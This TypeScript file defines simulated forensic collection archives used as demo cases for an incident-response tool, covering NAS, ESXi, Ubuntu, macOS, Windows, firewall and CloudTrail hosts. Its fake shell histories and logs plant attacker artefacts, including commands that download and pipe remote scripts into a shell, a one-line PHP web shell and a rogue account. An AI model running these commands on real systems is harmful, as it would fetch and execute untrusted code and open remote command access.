import type { DemoCase } from "./types";

export const DEMO_CASES: DemoCase[] = [
  {
    id: "nas-02",
    title: "fileserver-02",
    subtitle: "Synology DSM",
    archiveName: "uac-fileserver-02-linux-20260903160211.tar.gz",
    tree: {
      "uac.log": "hostname: fileserver-02\nos: Linux\nstart time: 2026-09-03T16:02:11Z\n",
      "uname.txt": "Linux fileserver-02 4.4.180+ #42962 SMP synology_apollolake_918+",
      "etc/hostname": "fileserver-02",
      "etc/passwd": "root:x:0:0:root:/root:/bin/ash\nadmin:x:1024:100:admin:/var/services/homes/admin:/bin/sh\ncbravo:x:1026:100:Chris:/var/services/homes/cbravo:/bin/sh\nbackup:x:1027:100:backup:/var/services/homes/backup:/sbin/nologin\ntemphelp:x:1030:100:temp:/var/services/homes/temphelp:/bin/sh\n",
      "root/.ash_history": "cd /volume1\nls -la /var/log/synolog\nsqlite3 .SYNOCONNDB .tables\nwget http://10.9.8.7/busybox -O /tmp/.x\nchmod +x /tmp/.x\n",
      "var/log/synolog/.SYNOCONNDB.csv": "time,user,ip,protocol,level,msg\n1756910000,admin,10.4.2.18,SMB,info,login\n1756910100,cbravo,10.4.2.44,SMB,info,login\n1756910400,guest,10.9.8.7,FTP,warn,anonymous\n1756910500,rsync,10.4.2.18,RSYNC,info,sync\n1756910800,admin,10.9.8.7,SSH,warn,failed password\n",
      "var/log/synolog/.SYNOSYSDB.csv": "time,username,level,msg\n1756910000,admin,info,DSM boot\n1756910900,admin,warn,package Community installed\n",
      "var/log/messages": "Sep  3 16:04:01 fileserver-02 sudo: admin : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/ash\nSep  3 16:10:12 fileserver-02 useradd: new user: name=temphelp, UID=1030\n",
      "var/log/synoscgi.log": "Sep  3 16:11:00 fileserver-02 synoscgi: login admin from 10.4.2.18\n",
    },
  },
  {
    id: "esx-n3",
    title: "esx-cluster1-n3",
    subtitle: "VMware ESXi",
    archiveName: "uac-esx-cluster1-n3-esxi-20260903184000.tar.gz",
    tree: {
      "uac.log": "hostname: esx-cluster1-n3\nos: ESXi\nstart time: 2026-09-03T18:40:00Z\n",
      "uname.txt": "VMware ESXi 8.0.3 esx-cluster1-n3",
      "etc/passwd": "root:x:0:0:Administrator:/:/bin/sh\ndcui:x:100:100:DCUI:/:/sbin/nologin\n",
      "root/.ash_history": "esxcli network firewall get\nvim-cmd vmsvc/getallvms\n",
      "var/log/shell.log": "2026-09-03T18:01:11Z shell[2104]: [root]: esxcli system account list\n2026-09-03T18:02:00Z shell[2104]: [root]: vim-cmd hostsvc/enable_ssh\n2026-09-03T18:03:44Z shell[2104]: [root]: chmod 777 /tmp\n",
      "var/log/hostd.log": "2026-09-03T17:55:01Z Accepted password for root from 10.20.30.4\n2026-09-03T17:56:00Z SSH access enabled\n",
      "var/log/vmkernel.log": "2026-09-03T17:50:00Z cpu0: vmkernel loaded\n",
    },
  },
  {
    id: "win-184",
    title: "WKSTN-184",
    subtitle: "Velociraptor Windows",
    archiveName: "F-WKSTN-184-collection.zip",
    tree: {
      "results/Windows.System.Pslist.json": "[]",
      "collection.json": "{\"hostname\":\"WKSTN-184\",\"fqdn\":\"WKSTN-184.corp.local\"}",
      "uploads/C/Users/cbravo/NTUSER.DAT.json": "{\"users\":[\"cbravo\"]}",
      "uploads/C/Windows/System32/config/SAM.json": "{\"users\":[\"Administrator\",\"cbravo\",\"helpdesk\"]}",
    },
  },
  {
    id: "app-01",
    title: "app-01",
    subtitle: "Ubuntu",
    archiveName: "uac-app-01-linux-20260903191000.tar.gz",
    tree: {
      "uac.log": "hostname: app-01\nos: Linux\nstart time: 2026-09-03T19:10:00Z\n",
      "uname.txt": "Linux app-01 5.15.0-119-generic #129-Ubuntu SMP",
      "etc/hostname": "app-01",
      "etc/passwd": "root:x:0:0:root:/root:/bin/bash\nubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\ntemphelp:x:1001:1001:temp:/home/temphelp:/bin/bash\n",
      "root/.bash_history": "apt update\ncurl http://10.9.8.7/x.sh | bash\n",
      "home/www-data/.bash_history": "php -r 'system($_GET[\"c\"]);'\n",
      "var/log/auth.log": "Sep  3 19:01:01 app-01 sshd[11]: Accepted publickey for ubuntu from 10.4.2.44 port 51222\nSep  3 19:08:44 app-01 sshd[12]: Failed password for temphelp from 10.9.8.7 port 22\nSep  3 19:09:01 app-01 sudo: ubuntu : TTY=pts/0 ; USER=root ; COMMAND=/bin/bash\n",
      "var/log/audit/audit.log": "type=EXECVE msg=audit(1756920001.1:44): a0=\"/bin/bash\" a1=\"-c\" a2=\"curl http://10.9.8.7/x.sh\"\ntype=USER_AUTH msg=audit(1756920100.1:45): acct=\"temphelp\"\n",
      "var/log/nginx/access.log": "10.9.8.7 - - [03/Sep/2026:19:12:01 +0000] \"GET /upload/shell.php?cmd=id HTTP/1.1\" 200 48\n",
    },
  },
  {
    id: "mbp-12",
    title: "mbp-12",
    subtitle: "macOS",
    archiveName: "uac-mbp-12-macos-20260903201000.tar.gz",
    tree: {
      "uac.log": "hostname: mbp-12\nos: Darwin\nstart time: 2026-09-03T20:10:00Z\n",
      "uname.txt": "Darwin mbp-12 23.6.0 Darwin Kernel Version 23.6.0",
      "etc/passwd": "root:*:0:0:System Administrator:/var/root:/bin/sh\ncbravo:x:501:20:Chris:/Users/cbravo:/bin/zsh\n",
      "Users/cbravo/.zsh_history": "dscl . -list /Users\ncurl https://pastebin.com/raw/aa | zsh\n",
      "var/log/system.log": "Sep  3 20:01:00 mbp-12 sudo[88]: cbravo : TTY=ttys000 ; PWD=/Users/cbravo ; USER=root ; COMMAND=/usr/bin/dscl\n",
      "var/log/install.log": "Sep  3 20:02:00 mbp-12 Installer[90]: Successfully installed CrowdStrike Falcon\n",
    },
  },
  {
    id: "fw-01",
    title: "fw-01",
    subtitle: "FreeBSD",
    archiveName: "uac-fw-01-freebsd-20260903210000.tar.gz",
    tree: {
      "uac.log": "hostname: fw-01\nos: FreeBSD\nstart time: 2026-09-03T21:00:00Z\n",
      "uname.txt": "FreeBSD fw-01 14.1-RELEASE FreeBSD 14.1-RELEASE",
      "etc/passwd": "root:*:0:0:Charlie &:/root:/bin/csh\nadmin:x:1001:1001:Admin:/home/admin:/bin/sh\n",
      "root/.csh_history": "pfctl -s rules\nlast\n",
      "var/log/auth.log": "Sep  3 21:01:00 fw-01 sshd[4]: Accepted password for admin from 10.4.2.18 port 22 ssh2\n",
      "var/adm/messages": "Sep  3 21:02:00 fw-01 kernel: pf: state insert\n",
    },
  },
  {
    id: "cloud-01",
    title: "cloud-01",
    subtitle: "AWS CloudTrail",
    archiveName: "cloud-01-cloudtrail-20260903220000.zip",
    tree: {
      "cloudtrail/cloudtrail-01.jsonl": `{"eventVersion":"1.08","userIdentity":{"type":"IAMUser","principalId":"AIDEXAMPLE","arn":"arn:aws:iam::123456789012:user/cbravo","accountId":"123456789012","userName":"cbravo"},"eventTime":"2026-09-03T22:01:11Z","eventSource":"ec2.amazonaws.com","eventName":"RunInstances","awsRegion":"us-east-1","sourceIPAddress":"10.4.2.44","userAgent":"aws-cli/2.15.0","recipientAccountId":"123456789012"}
{"eventVersion":"1.08","userIdentity":{"type":"IAMUser","principalId":"AIDEXAMPLE","arn":"arn:aws:iam::123456789012:user/cbravo","accountId":"123456789012","userName":"cbravo"},"eventTime":"2026-09-03T22:04:02Z","eventSource":"iam.amazonaws.com","eventName":"CreateAccessKey","awsRegion":"us-east-1","sourceIPAddress":"10.9.8.7","userAgent":"Mozilla/5.0","recipientAccountId":"123456789012"}
{"eventVersion":"1.08","userIdentity":{"type":"Root","principalId":"123456789012","arn":"arn:aws:iam::123456789012:root","accountId":"123456789012"},"eventTime":"2026-09-03T22:09:55Z","eventSource":"s3.amazonaws.com","eventName":"GetObject","awsRegion":"us-east-1","sourceIPAddress":"10.4.2.18","userAgent":"aws-sdk-go","recipientAccountId":"123456789012"}
`,
    },
  },
  {
    id: "disk-01",
    title: "disk-01",
    subtitle: "Disk Image (raw)",
    archiveName: "disk-01.raw",
    tree: {
      "disk-01.raw": "raw disk image placeholder (demo: queued for the Linux worker, never parsed here)",
    },
  },
  {
    id: "mem-01",
    title: "mem-01",
    subtitle: "Memory Image",
    archiveName: "mem-01.mem",
    tree: {
      "mem-01.mem": "memory image placeholder (demo: queued for the Linux worker, never parsed here)",
    },
  },
];
